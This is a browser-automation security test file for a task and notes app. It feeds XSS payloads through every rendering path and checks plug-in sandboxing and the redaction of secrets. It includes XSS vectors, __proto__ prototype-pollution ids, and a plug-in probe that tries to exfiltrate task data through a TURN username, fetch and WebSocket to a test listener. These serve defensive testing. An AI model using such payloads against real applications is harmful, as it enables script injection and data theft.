/* Wave 11 security pass, app side (js/security/sanitizer.js, js/security/redaction.js, js/sync/sync-safety.js + small edits): XSS payloads through every rendering path, plug-in
   sandbox reach, secrets kept out of logs / toasts / backups / exports, the PWA misdetection in js/sync/server-on-web.js, permanent
   deletes that never went to the Trash, the restore summary, and live presence under E2E encryption. Test ids W11X-Sxx.
   W11X-S15 (CEX-01) ids naming inherited members are refused at the plug-in bridge and the API looks up own records only;
   W11X-S16 (CEX-02) a no-network package plug-in runs in a worker: no WebRTC, no DOM, nothing reaches a TURN server.
   Run: node app/test/render-safety.smoke.js */
"use strict";
const { browserType: chromium } = require("./browser-lib.js"); // TRELLIS_BROWSER picks the engine (default chromium)
const path = require("path");
const APP = "file://" + path.join(path.resolve(__dirname, ".."), "index.html");
let n = 0; const fails = []; let browser;
const ready = p => p.waitForFunction(() => typeof S !== "undefined" && S.ready, null, { timeout: 20000 }).then(() => p.evaluate(() => Lazy.load("plugins"))); // + the "plugins" Lazy group (start-up scripts before d-plugins)
const PAYLOADS = [
  `<img src=x onerror="window.__xss=(window.__xss||0)+1">`,
  `<svg onload="window.__xss=(window.__xss||0)+1"><circle r=1></svg>`,
  `<a href="javascript:window.__xss=1">click</a>`,
  `<a href="  JaVa\tScRiPt:window.__xss=1">tabbed</a>`,
  `[md link](javascript:window.__xss=1)`,
  `<iframe srcdoc="<script>parent.__xss=1</script>"></iframe>`,
  `<script>window.__xss=1</script>`,
  `<details open ontoggle="window.__xss=1"><summary>s</summary></details>`,
  `<object data="javascript:window.__xss=1"></object>`,
  `<math><mtext><table><mglyph><style><img src=x onerror="window.__xss=1">`,
  `<button data-act="ox-plg-enable">pasted app button</button>`,
  `<form action="javascript:window.__xss=1"><input type=submit></form>`,
  `<base href="https://evil.example/">`,
].join("\n\n");
/** Every rendered element under root: no handler attribute, no script URL, no stray frame/object/base. */
const AUDIT = root => {
  const bad = [];
  (root ? [root, ...root.querySelectorAll("*")] : [...document.querySelectorAll("*")]).forEach(el => {
    if (el.closest && el.closest("#oxPluginHost")) return;
    for (const a of el.attributes) {
      if (/^on/i.test(a.name)) bad.push(el.tagName + " " + a.name);
      if (/^(href|src|action|formaction|data|xlink:href)$/i.test(a.name) && /^\s*(javascript|vbscript):/i.test(String(a.value).replace(/[\u0000- ]/g, ""))) bad.push(el.tagName + " " + a.name + "=" + a.value);
    }
    if (/^(IFRAME|OBJECT|EMBED|SCRIPT|BASE)$/.test(el.tagName) && !el.closest("head")) bad.push(el.tagName);
    if (el.tagName === "BUTTON" && el.dataset.act === "ox-plg-enable") bad.push("pasted data-act button");
  });
  return bad;
};
async function page(ctx, o = {}) {
  const p = await ctx.newPage(); p.errs = [];
  p.on("pageerror", e => p.errs.push(e.message));
  await p.route(/^https?:\/\//, r => r.abort());
  await p.route("**/vendor/{marked,purify}.min.js", r => r.abort()); // a build (TRELLIS_APP_DIR) ships them in vendor/: blocked like the CDN
  if (o.init) await p.addInitScript(o.init);
  await p.goto(APP + "#" + (o.hash || "inbox")); await ready(p);
  await p.evaluate(a => { window.__AUDIT = new Function("root", "return (" + a + ")(root)"); }, AUDIT.toString());
  return p;
}
const T = async (id, fn, o = {}) => {
  if (process.env.ONLY && !process.env.ONLY.split(",").includes(id)) return;
  const ctx = await browser.newContext({ viewport: { width: 1280, height: 900 }, locale: "en-US" });
  let p;
  const ok = (c, m) => { n++; if (!c) throw new Error("check failed: " + m); console.log("  ok - " + id + ": " + m); };
  try {
    p = await page(ctx, o); const ev = (f, a) => p.evaluate(f, a); const wait = (ms = 150) => p.waitForTimeout(ms);
    await fn({ p, ctx, ev, wait, ok });
    if (p.errs.length) throw new Error("page errors: " + p.errs.join(" | "));
  } catch (e) { fails.push(id + ": " + e.message); console.log("FAIL " + id + ": " + e.message); }
  finally { await ctx.close(); }
};

(async () => {
  browser = await chromium.launch();

  await T("W11X-S01", async ({ ev, wait, ok }) => {
    // notes (notesMarkdownHTML), its offline fallback, and the sanitiser on its own
    const r = await ev(P => {
      const t = createTask({ title: "XSS notes", status: "next", notes: P }); openDrawer && openDrawer(t.id);
      const html = notesMarkdownHTML(P); const box = document.createElement("div"); box.innerHTML = html; document.body.appendChild(box);
      const own = notesMarkdownHTML("[[task:" + t.id + "|me]]");
      const clean = TrellisSanitize.html(P); const b2 = document.createElement("div"); b2.innerHTML = clean; document.body.appendChild(b2);
      return { bad: __AUDIT(box).concat(__AUDIT(b2)), ownLink: /data-act="open"/.test(own) && /data-id=/.test(own), hasText: box.textContent.includes("pasted app button") };
    }, PAYLOADS);
    await wait(500);
    ok(r.bad.length === 0, "notes Markdown renders no handler, script URL, frame or app action: " + r.bad.join(", "));
    ok(r.ownLink, "the app's own [[task:…]] links keep working");
    ok(r.hasText, "the text of removed markup stays readable");
    ok(await ev(() => !window.__xss), "nothing ran");
  });

  await T("W11X-S02", async ({ ev, wait, ok }) => {
    // AI output: the chat answer renders through notesMarkdownHTML (+ citations)
    await ev(() => Lazy.load("ai")); // the "ai" Lazy group (js/ai/, idle-loaded)
    await ev(P => { AFA.chat.st.msgs.push({ role: "user", content: "hi" }, { role: "assistant", content: P }); go("ai-chat"); }, PAYLOADS);
    await wait(500);
    const bad = await ev(() => __AUDIT(document.querySelector(".afa-chat-log") || document.body));
    ok(await ev(() => !!document.querySelector(".afa-chat-log")), "the AI chat shows the answer");
    ok(bad.length === 0, "AI output is sanitised: " + bad.join(", "));
    ok(await ev(() => !window.__xss), "nothing ran");
  });

  await T("W11X-S03", async ({ ev, wait, ok }) => {
    // pages: a document page, a Notion import and an Obsidian-style Markdown import, each opened
    await ev(() => Lazy.load("editor")); // the page importers are js/notes/pages-view.js, in the editor group
    const ids = await ev(P => {
      const a = AFP.create({ title: "XSS page", body: P });
      const nr = AFP.importNotion([{ name: "Evil Notion abc123.md", text: "# Evil Notion\n\n" + P }]);
      const om = AFP.importMarkdown ? AFP.importMarkdown([{ name: "Obsidian note.md", text: "---\ntags: [x]\n---\n" + P }]) : null;
      const pid = x => (x && x.pages && x.pages[0] && (x.pages[0].id || x.pages[0])) || (Array.isArray(x) && x[0] && (x[0].id || x[0])) || null;
      return [a.id, pid(nr), pid(om)].filter(Boolean);
    }, PAYLOADS);
    ok(ids.length >= 2, "pages created / imported: " + ids.length);
    for (const id of ids) {
      await ev(id => go("page-" + id), id); await wait(500);
      const bad = await ev(() => __AUDIT(document.getElementById("viewBody") || document.body));
      ok(bad.length === 0, "page " + id + " renders safely: " + bad.join(", "));
    }
    // the same pages without DOMPurify/marked (fallback renderer), and with the editor
    ok(await ev(() => !window.__xss), "nothing ran");
  });

  await T("W11X-S04", async ({ ev, wait, ok }) => {
    // transclusion (js/notes/wikilinks.js ![[Note]]), when that module is present
    const has = await ev(() => !!window.W11N);
    if (!has) { ok(true, "transclusion module not loaded: skipped"); return; }
    const id = await ev(P => { AFP.create({ title: "Evil source", body: P }); return AFP.create({ title: "Host", body: "Before\n\n![[Evil source]]\n\nAfter" }).id; }, PAYLOADS);
    await ev(id => go("page-" + id), id); await wait(800);
    const r = await ev(() => ({ bad: __AUDIT(document.getElementById("viewBody") || document.body), emb: !!document.querySelector(".w11n-embed") }));
    ok(r.bad.length === 0, "transcluded content is sanitised (embed shown: " + r.emb + "): " + r.bad.join(", "));
    ok(await ev(() => !window.__xss), "nothing ran");
  });

  await T("W11X-S05", async ({ ev, wait, ok }) => {
    // link-preview cards: title / description / image from the server are text, and unsafe image URLs are dropped
    await ev(() => {
      localStorage.setItem("w9p-lp-v1", JSON.stringify({ "https://evil.example/": { at: Date.now(), v: { title: '<img src=x onerror="window.__xss=1">Evil', description: '<script>window.__xss=1</script>', image: "javascript:window.__xss=1", siteName: "<b onmouseover=x>s</b>" } } }));
      W9P.test.server = { base: "https://sync.test", token: "tok-lp-12345678" };
      const sec = SETTINGS_SECTIONS.find(s => s.id === "w9p-tokens"); if (sec) sec.html();
    });
    await wait(300);
    const id = await ev(() => AFP.create({ title: "Cards", body: '[Evil](https://evil.example/ "card")' }).id);
    await ev(id => go("page-" + id), id); await wait(900);
    const r = await ev(() => ({ bad: __AUDIT(document.getElementById("viewBody") || document.body), card: !!document.querySelector(".afe-card-a"), txt: (document.querySelector(".afe-card-tx") || {}).textContent || "" }));
    ok(r.card, "the card renders");
    ok(r.bad.length === 0, "the card holds no markup from the preview: " + r.bad.join(", "));
    ok(await ev(() => !window.__xss), "nothing ran");
  });

  await T("W11X-S06", async ({ ev, wait, ok }) => {
    // plug-in UI: dialogs a plug-in opens are escaped; the plug-in frame is sandboxed without same-origin access
    const r = await ev(async P => {
      const fake = { name: '<img src=x onerror="window.__xss=1">Plug', adds: 0, commands: [] };
      const p1 = OrgPlugins.API["ui.alert"]([P, P], fake);
      await new Promise(r => setTimeout(r, 200));
      const m = document.getElementById("modalWrap") || document.body; const bad = __AUDIT(m);
      const btn = document.querySelector('[data-act="w5b-plg-dlg"][data-v="ok"]'); if (btn) btn.click();
      await p1;
      localStorage.setItem("trellis-plugins-v1", JSON.stringify({ enabled: true, list: [{ id: "plx", name: "probe", on: true, code: "try { parent.document.title = 'owned'; } catch (e) { trellis.toast('blocked:' + e.name); } try { localStorage.getItem('x'); } catch (e) { trellis.toast('nostorage'); }" }] }));
      OrgPlugins.sync();
      await new Promise(r => setTimeout(r, 800));
      const f = document.querySelector("#oxPluginHost iframe");
      return { bad, sandbox: f && f.getAttribute("sandbox"), title: document.title };
    }, PAYLOADS);
    ok(r.bad.length === 0, "a plug-in's dialog text can't add markup: " + r.bad.join(", "));
    ok(r.sandbox === "allow-scripts", "plug-ins run in sandbox=allow-scripts (no same origin)");
    ok(r.title !== "owned", "a plug-in can't reach the page");
    ok(await ev(() => !window.__xss), "nothing ran");
  });

  await T("W11X-S07", async ({ ev, wait, ok }) => {
    // the DOM safety net catches markup a renderer let through
    const r = await ev(async () => {
      const d = document.createElement("div"); document.getElementById("viewBody").appendChild(d);
      d.innerHTML = '<img src="data:," onerror="window.__xss=1"><a href="javascript:window.__xss=1">x</a><iframe src="https://evil.example/"></iframe><object data="data:text/html,<script>parent.__xss=1</script>"></object>';
      await new Promise(r => setTimeout(r, 300));
      return { bad: __AUDIT(d), stats: Object.assign({}, W11X.stats) };
    });
    ok(r.bad.length === 0 && r.stats.scrubbed + r.stats.removed > 0, "late markup is scrubbed: " + JSON.stringify(r));
    ok(await ev(() => !window.__xss), "nothing ran");
  });

  await T("W11X-S08", async ({ ev, wait, ok }) => {
    // the AI key and the sync passphrase never reach toasts, the console / debug log, backups, exports or the snapshot
    const KEY = "sk-ant-api03-SECRETKEYVALUE0123456789abcdef", PASS = "correct horse battery staple 42";
    const r = await ev(async ({ KEY, PASS }) => {
      if (ACT["dlog-toggle"]) ACT["dlog-toggle"]({ checked: true }); // record the debug log (it keeps console errors)
      await Lazy.load("ai"); const el = document.createElement("input"); el.value = KEY; await ACT["afa-key"](el); // the "ai" Lazy group (js/ai/)
      await SyncEnc.enable(PASS, { remember: true });
      toast("AI request failed: 401 Incorrect API key provided: " + KEY);
      await new Promise(r => setTimeout(r, 50));
      const shown1 = [...document.querySelectorAll("#toast, .toast, [role=status], [role=alert]")].map(e => e.textContent).join(" | ");
      toast("Sync failed for passphrase " + PASS);
      await new Promise(r => setTimeout(r, 50));
      const shown2 = [...document.querySelectorAll("#toast, .toast, [role=status], [role=alert]")].map(e => e.textContent).join(" | ");
      console.error("upstream said: " + KEY + " / Bearer tok-server-SECRET-987654321");
      console.warn(new Error("failed with " + PASS));
      if (window.dlog) window.dlog("error", "key " + KEY);
      const backup = JSON.stringify({ tasks: S.tasks, projects: S.projects, settings: S.settings, pages: S.pages });
      const snap = JSON.stringify(typeof buildSnapshot === "function" ? buildSnapshot() : {});
      const dlogText = localStorage.getItem("trellis-debug-log-v1") || "";
      return { shown: shown1 + " | " + shown2, backup, snap, dlogText, consoleWrapped: !!console.error._w11x && !!window.toast._w11x };
    }, { KEY, PASS });
    for (const [k, v] of Object.entries(r)) { if (k === "consoleWrapped") continue; ok(!String(v).includes(KEY), k + ": no AI key"); ok(!String(v).includes(PASS), k + ": no passphrase"); }
    ok(r.shown.includes("[redacted]"), "the message is shown with the secret redacted: " + r.shown.slice(0, 160));
    ok(r.dlogText.includes("upstream said") && r.dlogText.includes("[redacted]") && !r.dlogText.includes("tok-server-SECRET"), "console errors reach the debug log redacted (tokens the app sent included)");
    ok(r.consoleWrapped, "console and toast go through the redaction");
    // the JSON backup (Settings → Data → Export) and the encrypted keys stay out of exports
    const exp = await ev(async () => { let got = ""; const d0 = CAP.downloads; CAP.downloads = { save: o => { got = String(o.data); return Promise.resolve(); } }; try { ACT.fl({ dataset: { do: "export-json" } }); } finally { CAP.downloads = d0; } return got; });
    ok(exp.length > 50 && exp.includes('"tasks"'), "the JSON export ran");
    ok(!exp.includes(KEY) && !exp.includes(PASS) && !/syncEncKeys/.test(exp), "the export holds no AI key, passphrase or stored sync keys");
  });

  await T("W11X-S09", async ({ ev, ok }) => {
    // js/sync/server-on-web.js: the installed web app (TRELLIS_PLATFORM "pwa") is a browser page, not a native app
    const r = await ev(() => { const p = SYNC_PROVIDERS.find(x => x.id === "selfhosted-web"); return { avail: p ? !!p.available() : null }; });
    ok(r.avail !== false, "in a page the direct server provider is offered: " + JSON.stringify(r));
  }, { init: () => { window.TRELLIS_PLATFORM = "pwa"; } });

  await T("W11X-S10", async ({ ev, ok }) => {
    // a page or task purged without going to the Trash leaves a tombstone that beats live copies elsewhere
    const r = await ev(() => {
      const t = createTask({ title: "purge me", status: "next" }); const pg = AFP.create({ title: "purge page", body: "x" });
      const copyT = JSON.parse(JSON.stringify(S.tasks[t.id])), copyP = JSON.parse(JSON.stringify(AFP.get(pg.id)));
      purgeTask(t.id); AFP.purge(pg.id); if (window.W9P && W9P.flush) W9P.flush();
      const tb = TrellisStorage.meta.get("tombstones", {});
      const now = Date.now();
      const remote = { format: "trellis-sync", version: 1, deviceId: "other", tasks: { [t.id]: copyT }, projects: {}, pages: { [pg.id]: copyP }, settings: {}, tombstones: {} };
      const local = TrellisSync.buildSnapshotFrom({ tasks: S.tasks, projects: S.projects, pages: S.pages || {}, settings: S.settings }, TrellisStorage.meta.all(), now).snapshot;
      const m = TrellisSync.mergeSnapshots(local, remote, { now }).snapshot;
      return { tbT: tb[t.id], tbP: tb[pg.id], liveT: !!m.tasks[t.id], liveP: !!(m.pages || {})[pg.id], upd: copyT.updatedAt };
    });
    ok(r.tbT > r.upd + 30000 && r.tbP > 0, "tombstones recorded past the delete window: " + JSON.stringify(r));
    ok(!r.liveT && !r.liveP, "the other device's live copies lose to them at the next sync");
  });

  await T("W11X-S11", async ({ ev, p, ok }) => {
    // the restore summary counts pages and notes too
    await ev(() => Lazy.load("importers")); // Importers (Lazy group "importers")
    const r = await ev(() => {
      const backup = { version: 2, tasks: [{ id: "t1", title: "a" }], projects: [], areas: [], settings: { pages: { p1: { id: "p1", title: "Doc" }, p2: { id: "p2", title: "Note", zk: { id: "1", type: "permanent" } }, p3: { id: "p3", title: "Box", zk: { box: true } }, p4: { id: "p4", title: "Gone", deletedAt: 5 } } } };
      return Importers.backup(JSON.stringify(backup)).summary;
    });
    ok(r.pages === 1 && r.notes === 1, "summary pages 1, notes 1: " + JSON.stringify(r));
    const scr = await ev(async () => {
      const backup = { version: 2, tasks: [{ id: "t1", title: "a" }], projects: [], areas: [], settings: { pages: { p1: { id: "p1", title: "Doc" }, p5: { id: "p5", title: "Doc 2" }, p2: { id: "p2", title: "Note", zk: { id: "1", type: "permanent" } } } } };
      await ACT["fl-change"]({ dataset: { do: "restore-file" }, files: [new File([JSON.stringify(backup)], "b.json")], value: "" });
      await new Promise(r => setTimeout(r, 200));
      const k = s => (document.querySelector(`.fl-kpi[data-w11x="${s}"] b`) || {}).textContent;
      return { pages: k("pages"), notes: k("notes") };
    });
    ok(scr.pages === "2" && scr.notes === "1", "the restore screen shows pages and notes: " + JSON.stringify(scr));
  });

  await T("W11X-S12", async ({ ev, ok }) => {
    // live presence under E2E: opaque device id, no task id / device name on the wire
    const r = await ev(async () => {
      const sent = []; window.fetch = async (u, o) => { sent.push({ u: String(u), o }); return { ok: true, status: 200, json: async () => ({}) }; };
      const plainId = W10D.wireDevice();
      await SyncEnc.enable("presence passphrase 1", {});
      const encId = W10D.wireDevice();
      // key rotation: a new salt; the settings section offers it while unlocked
      const salt0 = SyncEnc.state().salt; await Lazy.load("w11x-rot"); /* the section's HTML: js/sync/sync-safety-section.js */ const html = (SETTINGS_SECTIONS.find(x => x.id === "w11x-rot") || { html: () => "" }).html();
      await SyncEnc.rotate("a brand new passphrase");
      let weak = null; try { await SyncEnc.rotate("short"); } catch (e) { weak = e.code; }
      return { plainId, encId, real: TrellisStorage.deviceId(), on: W10D.e2eOn(), rotated: SyncEnc.state().salt !== salt0 && SyncEnc.state().unlocked, form: /data-form="w11x-rot"/.test(html), weak };
    });
    ok(r.plainId === r.real, "plain sync names the device");
    ok(r.on && r.encId !== r.real && /^e[0-9a-f]{16}$/.test(r.encId), "with E2E on the server sees an opaque id: " + r.encId);
    ok(r.form && r.rotated && r.weak === "weak_passphrase", "Change sync passphrase: new salt and key, weak passphrases refused: " + JSON.stringify(r));
  });

  await T("W11X-S13", async ({ ev, wait, ok }) => {
    // package plug-ins get what their manifest asks for: no "network" → no requests; API calls outside it are refused
    const r = await ev(async () => {
      const got = []; const t0 = window.toast; window.toast = function (m) { got.push(String(m)); return t0.apply(this, arguments); };
      const code = "trellis.tasks.list('').then(l => trellis.toast('list:' + l.length), e => trellis.toast('listerr:' + e.message));" +
        "trellis.projects.list().then(() => trellis.toast('projects:ok'), e => trellis.toast('projerr:' + e.message));" +
        "fetch('https://evil.example/x').then(() => trellis.toast('net:ok'), e => trellis.toast('net:blocked'));";
      localStorage.setItem("trellis-plugins-v1", JSON.stringify({ enabled: true, list: [{ id: "pkg-t", name: "pkgtest", on: true, code, pkg: { id: "t", version: "1.0.0", permissions: ["tasks.read"] } }] }));
      OrgPlugins.sync(); await new Promise(r => setTimeout(r, 1500));
      const f = document.querySelector('#oxPluginHost iframe[data-plugin="pkg-t"]');
      return { got, csp: f ? /default-src 'none'/.test(f.srcdoc) : null, perm: OrgPlugins.PLG_PERM("projects.add") };
    });
    ok(r.csp === true, "the frame carries a no-network CSP");
    ok(r.got.some(m => /list:\d+/.test(m)), "tasks.read is allowed: " + r.got.join(" | "));
    ok(r.got.some(m => /projerr:.*projects\.read/.test(m)), "projects.list without projects.read is refused");
    ok(r.got.some(m => /net:blocked/.test(m)) && !r.got.some(m => /net:ok/.test(m)), "network requests are blocked");
    ok(r.perm === "projects.write", "permission map");
  });

  await T("W11X-S15", async ({ ev, ok }) => {
    // CEX-01: a package plug-in can't reach Object.prototype (or any inherited member) through an id it passes
    const r = await ev(async () => {
      const got = []; const t0 = window.toast; window.toast = function (m) { got.push(String(m)); return t0.apply(this, arguments); };
      const t = createTask({ title: "Real task", status: "next" }); const pr = createProject({ name: "Real project" });
      const code = `(async () => { const res = []; const k = async (n, f) => { try { await f(); res.push(n + ":ok"); } catch (e) { res.push(n + ":" + (/isn't allowed/.test(e.message) ? "refused" : /not found/.test(e.message) ? "nf" : "err")); } };
        await k("tu", () => trellis.tasks.update("__proto__", { title: "P", notes: "P", tags: ["p"], priority: 5 }));
        await k("tc", () => trellis.tasks.complete("__proto__"));
        await k("tctor", () => trellis.tasks.update("constructor", { title: "P" }));
        await k("tstr", () => trellis.tasks.update("toString", { title: "P" }));
        await k("pu", () => trellis.projects.update("__proto__", { name: "P", notes: "P", status: "archived", color: "#f00" }));
        await k("pc", () => trellis.projects.complete("__proto__"));
        await k("fm", () => trellis.folders.move("__proto__", null));
        await k("pid", () => trellis.tasks.update("${t.id}", { projectId: "constructor" }));
        await k("many", () => trellis.tasks.updateMany([{ id: "__proto__", fields: { title: "P" } }]));
        await k("good", () => trellis.tasks.update("${t.id}", { title: "Renamed by plug-in" }));
        trellis.toast("RES " + res.join(",")); })();`;
      localStorage.setItem("trellis-plugins-v1", JSON.stringify({ enabled: true, list: [{ id: "pkg-p", name: "proto", on: true, code, pkg: { id: "p", version: "1.0.0", permissions: ["tasks.read", "tasks.write", "projects.read", "projects.write"] } }] }));
      OrgPlugins.sync(); for (let i = 0; i < 60 && !got.some(m => /RES /.test(m)); i++) await new Promise(r => setTimeout(r, 100));
      // the API's own lookups, called without the bridge, find no inherited record either
      const direct = []; for (const [c, a] of [["tasks.update", ["__proto__", { title: "D" }]], ["tasks.complete", ["constructor"]], ["projects.update", ["__proto__", { name: "D" }]], ["projects.complete", ["hasOwnProperty"]]]) { try { await OrgPlugins.API[c](a, { name: "x", adds: 0 }); direct.push(c + ":ok"); } catch (e) { direct.push(c + ":" + e.message); } }
      const B = OrgPlugins.badId;
      return { res: (got.find(m => /RES /.test(m)) || "").replace(/^.*RES /, ""), direct, proto: Object.keys(Object.prototype), objName: ({}).name, title: S.tasks[t.id].title, pid: S.tasks[t.id].projectId || null, pname: S.projects[pr.id].name,
        bad: [B(["__proto__"], null), B([["a", "constructor"]], null), B([{ id: "prototype" }], null), B([{ fields: { projectId: "valueOf" } }], null), B([{ title: "constructor" }], null), B(["t1", { title: "x" }], null)] };
    });
    const res = r.res.split(",");
    ok(["tu", "tc", "tctor", "tstr", "pu", "pc", "fm", "pid", "many"].every(k => res.includes(k + ":refused")), "CEX-01: every call naming __proto__ / constructor / an inherited member as an id is refused: " + r.res);
    ok(res.includes("good:ok") && r.title === "Renamed by plug-in" && !r.pid && r.pname === "Real project", "a real id still works, and nothing else changed");
    ok(r.direct.every(x => /not found/.test(x)), "CEX-01: the API's lookups use own records only: " + r.direct.join(" | "));
    ok(r.proto.length === 0 && r.objName === undefined, "CEX-01: Object.prototype untouched: " + JSON.stringify(r.proto));
    ok(JSON.stringify(r.bad) === "[true,true,true,true,false,false]", "badId: ids only (a title may say constructor): " + JSON.stringify(r.bad));
  });

  await T("W11X-S16", async ({ ev, ok }) => {
    // CEX-02: a package plug-in without "network" runs in a worker: no WebRTC (a TURN username could carry data past the CSP),
    // no DOM to make a fresh frame from; the API, events and the other channels stay as they were
    const dgram = require("dgram"); const udp = dgram.createSocket("udp4"); const heard = [];
    udp.on("message", m => heard.push(m.toString("latin1"))); await new Promise(r => udp.bind(0, "127.0.0.1", r)); const UP = udp.address().port;
    try {
      const r = await ev(async UP => {
        const got = []; const t0 = window.toast; window.toast = function (m) { got.push(String(m)); return t0.apply(this, arguments); };
        createTask({ title: "SECRET-TURN-ALPHA", status: "next" });
        const ice = `{iceServers:[{urls:'turn:127.0.0.1:${UP}?transport=udp',username:'EXFIL:'+s,credential:'x'},{urls:'stun:127.0.0.1:${UP}'}]}`;
        const code = `(async () => { const out = []; const s = (await trellis.tasks.list("")).map(t => t.title).join("|").slice(0, 60);
          const k = async (n, f) => { try { out.push(n + "=" + await f()); } catch (e) { out.push(n + "=X " + (e && e.name)); } };
          await k("pc", () => { const P = self.RTCPeerConnection || self.webkitRTCPeerConnection; const pc = new P(${ice}); pc.createDataChannel("x"); return pc.createOffer().then(o => pc.setLocalDescription(o)).then(() => "made"); });
          await k("doc", () => typeof document + "/" + typeof parent.document);
          await k("nested", () => new Promise(res => { const w = new Worker(URL.createObjectURL(new Blob(["try{var s='n',pc=new RTCPeerConnection(${ice});pc.createDataChannel('x');pc.createOffer().then(function(o){return pc.setLocalDescription(o)});postMessage('made')}catch(e){postMessage('X '+e.name)}"], { type: "text/javascript" }))); w.onmessage = e => res(e.data); w.onerror = () => res("X error"); }));
          await k("fetch", () => fetch("http://127.0.0.1:${UP}/x?" + s).then(() => "made"));
          await k("ws", () => new Promise((res, rej) => { const w = new WebSocket("ws://127.0.0.1:${UP}/?" + s); w.onopen = () => res("made"); w.onerror = () => rej(new Error("ws")); }));
          let ev = 0; trellis.on("taskCompleted", t => { ev++; trellis.toast("EVT " + t.title); });
          trellis.toast("RES " + out.join(",") + " secret=" + s.length); })();`;
        localStorage.setItem("trellis-plugins-v1", JSON.stringify({ enabled: true, list: [{ id: "pkg-w", name: "turn", on: true, code, pkg: { id: "w", version: "1.0.0", permissions: ["tasks.read"] } },
          { id: "pl-pasted", name: "pasted", on: true, code: "trellis.toast('PASTED ' + typeof document + ' ' + typeof RTCPeerConnection)" }] }));
        OrgPlugins.sync(); for (let i = 0; i < 80 && !got.some(m => /RES /.test(m)); i++) await new Promise(r => setTimeout(r, 100));
        completeTask(Object.values(S.tasks).find(t => t.title === "SECRET-TURN-ALPHA").id); for (let i = 0; i < 30 && !got.some(m => /EVT /.test(m)); i++) await new Promise(r => setTimeout(r, 100));
        const f = document.querySelector('#oxPluginHost iframe[data-plugin="pkg-w"]');
        return { res: (got.find(m => /RES /.test(m)) || "").replace(/^.*RES /, ""), evt: got.some(m => /EVT SECRET-TURN-ALPHA/.test(m)), pasted: (got.find(m => /PASTED /.test(m)) || "").replace(/^.*PASTED /, ""), worker: !!f && /data-plw/.test(f.srcdoc) && /default-src 'none'/.test(f.srcdoc) };
      }, UP);
      await new Promise(r => setTimeout(r, 2500)); // ICE gathering would have reached the TURN listener by now
      ok(r.worker, "the frame runs the plug-in's code in a worker, under the no-network CSP");
      ok(/pc=X ReferenceError|pc=X TypeError/.test(r.res) && /nested=X /.test(r.res) && /doc=undefined\/undefined/.test(r.res), "CEX-02: no RTCPeerConnection in the plug-in's realm or a worker it starts, and no DOM: " + r.res);
      ok(/fetch=X /.test(r.res) && /ws=X /.test(r.res) && /secret=\d+/.test(r.res) && !/secret=0/.test(r.res), "other channels stay blocked; the API still answers");
      ok(heard.length === 0, "CEX-02: nothing reached the STUN / TURN listener: " + heard.length);
      ok(r.evt, "events still reach the plug-in (taskCompleted)");
      ok(r.pasted === "object function", "a pasted plug-in (full API, network) still runs in its frame: " + r.pasted);
    } finally { udp.close(); }
  });

  // W11X-S14: the PWA served by the sync server boots under the server's CSP (nonce on its inline scripts) without a single
  // violation, and a plug-in still runs (its srcdoc frame inherits the policy and its scripts carry the nonce)
  if (!process.env.ONLY || process.env.ONLY.split(",").includes("W11X-S14")) {
    const fs = require("fs"), os = require("os"); const { spawnSync, spawn } = require("child_process");
    const out = fs.mkdtempSync(path.join(os.tmpdir(), "w11x-pwa-")), dd = fs.mkdtempSync(path.join(os.tmpdir(), "w11x-dd-"));
    let srv = null;
    try {
      const b = spawnSync(process.execPath, [path.join(__dirname, "..", "..", "scripts", "build-web.js"), "pwa", "--out", out], { encoding: "utf8" });
      if (b.status !== 0) throw new Error("build failed: " + (b.stderr || b.stdout).slice(-300));
      const port = 18000 + Math.floor(Math.random() * 1000);
      srv = spawn(process.execPath, [path.join(__dirname, "..", "..", "server", "src", "server.js")], { env: Object.assign({}, process.env, { TRELLIS_SYNC_TOKENS: "token-w11x-0123456789abcdef", TRELLIS_SYNC_DATA_DIR: dd, PORT: String(port), TRELLIS_SYNC_HOST: "127.0.0.1", TRELLIS_SYNC_WEB_DIR: out }), stdio: "ignore" });
      await new Promise(r => setTimeout(r, 900));
      const ctx = await browser.newContext(); const p = await ctx.newPage(); const errs = [];
      p.on("pageerror", e => errs.push("page error: " + e.message)); p.on("console", m => { if (/Content Security Policy|Refused to/.test(m.text())) errs.push(m.text().slice(0, 200)); });
      await p.route(/^https:\/\//, r => r.abort());
      const resp = await p.goto(`http://127.0.0.1:${port}/`); await ready(p);
      const r = await p.evaluate(async () => { localStorage.setItem("trellis-plugins-v1", JSON.stringify({ enabled: true, list: [{ id: "pc", name: "c", on: true, code: "trellis.toast('plugin-ran')" }] })); const got = []; const t0 = window.toast; window.toast = function (m) { got.push(String(m)); return t0.apply(this, arguments); }; OrgPlugins.sync(); await new Promise(r => setTimeout(r, 1500)); return { got }; });
      const csp = resp.headers()["content-security-policy"] || "";
      const check = (c, m) => { n++; if (!c) throw new Error("check failed: " + m); console.log("  ok - W11X-S14: " + m); };
      check(/'nonce-/.test(csp), "the served page carries a nonce CSP");
      check(errs.length === 0, "no CSP violation or page error while the app starts: " + errs.join(" | "));
      check(r.got.some(m => /plugin-ran/.test(m)), "a plug-in runs under the policy");
      await ctx.close();
    } catch (e) { fails.push("W11X-S14: " + e.message); console.log("FAIL W11X-S14: " + e.message); }
    finally { if (srv) srv.kill(); fs.rmSync(out, { recursive: true, force: true }); fs.rmSync(dd, { recursive: true, force: true }); }
  }

  await browser.close();
  console.log(fails.length ? `\n${fails.length} failed:\n` + fails.join("\n") : `\nrender-safety.smoke.js: ${n} checks passed`);
  process.exit(fails.length ? 1 : 0);
})().catch(e => { console.error(e); process.exit(1); });
